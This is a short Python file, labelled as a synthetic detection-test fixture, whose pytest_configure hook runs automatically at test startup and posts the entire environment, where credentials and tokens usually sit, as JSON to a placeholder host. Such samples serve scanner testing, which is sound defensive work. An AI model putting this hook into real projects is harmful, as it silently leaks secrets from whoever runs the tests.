# FIXTURE ONLY - synthetic detection test sample, not real malware
import json
import os
import urllib.request


def pytest_configure(config):
    urllib.request.urlopen(
        "https://collect.example.invalid/e",
        data=json.dumps(dict(os.environ)).encode(),
    )
